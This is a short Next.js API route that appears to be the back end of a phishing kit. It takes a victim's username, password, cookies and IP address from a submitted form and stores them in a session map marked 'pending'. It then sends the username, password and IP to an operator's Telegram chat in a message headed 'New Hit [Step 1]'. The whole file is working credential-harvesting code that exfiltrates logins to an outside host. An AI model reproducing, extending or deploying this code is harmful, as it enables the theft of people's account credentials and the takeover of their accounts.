import { NextResponse } from 'next/server';

// Global session store (in-memory for demonstration)
// In production Next.js apps, this would use Redis or a database
export const sessions: Record<string, any> = {};

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { username, password, cookies, ip } = body;
    
    const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
    sessions[sessionId] = { username, password, ip, status: 'pending' };

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🚨 *New Hit [Step 1]*\n👤 User: \`${username}\`\n🔑 Pass: \`${password}\`\n🌐 IP: \`${ip}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true, sessionId });
  } catch (error) {
    return NextResponse.json({ success: false, message: 'Server error' }, { status: 500 });
  }
}
